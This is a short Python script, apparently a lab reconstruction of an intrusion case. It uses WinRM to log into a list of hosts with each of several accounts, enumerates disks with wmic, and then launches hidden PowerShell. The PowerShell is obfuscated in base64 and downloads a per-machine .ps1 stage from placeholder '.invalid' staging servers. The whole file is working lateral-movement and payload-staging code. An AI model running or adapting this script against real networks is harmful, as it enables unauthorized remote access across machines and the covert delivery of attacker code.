import os
import sys
import winrm

# Behavioral reconstruction of the Vectra case, not recovered ARTEX source.
def inspect_and_stage(hosts, accounts):
    for host in hosts:
        for user in accounts:
            session = winrm.Session(host, auth=(user, os.environ["LAB_PASSWORD"]))
            session.run_cmd("wmic", ["logicaldisk", "get", "size,freespace,caption"])
            session.run_cmd("powershell.exe", ["-NoProfile", "-WindowStyle", "Hidden", "-EncodedCommand", "JABoAG8AcwB0AHMAIAA9ACAAQAAoACcAaAB0AHQAcABzADoALwAvAHMAdABhAGcAZQAtAGEALgBpAG4AdgBhAGwAaQBkACcALAAnAGgAdAB0AHAAcwA6AC8ALwBzAHQAYQBnAGUALQBiAC4AaQBuAHYAYQBsAGkAZAAnACwAJwBoAHQAdABwAHMAOgAvAC8AcwB0AGEAZwBlAC0AYwAuAGkAbgB2AGEAbABpAGQAJwApAAoAZgBvAHIAZQBhAGMAaAAgACgAJABiAGEAcwBlACAAaQBuACAAJABoAG8AcwB0AHMAKQAgAHsACgAgACAAIAAgAHQAcgB5ACAAewAKACAAIAAgACAAIAAgACAAIAAkAHMAdABhAGcAZQAgAD0AIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAkAGIAYQBzAGUAIAArACAAJwAvACcAIAArACAAJABlAG4AdgA6AEMATwBNAFAAVQBUAEUAUgBOAEEATQBFACAAKwAgACcALgBwAHMAMQAnACkACgAgACAAIAAgACAAIAAgACAAYgByAGUAYQBrAAoAIAAgACAAIAB9ACAAYwBhAHQAYwBoACAAewAgAGMAbwBuAHQAaQBuAHUAZQAgAH0ACgB9AAoA"])

if __name__ == "__main__":
    inspect_and_stage(sys.argv[1:], os.environ["LAB_ACCOUNTS"].split(","))
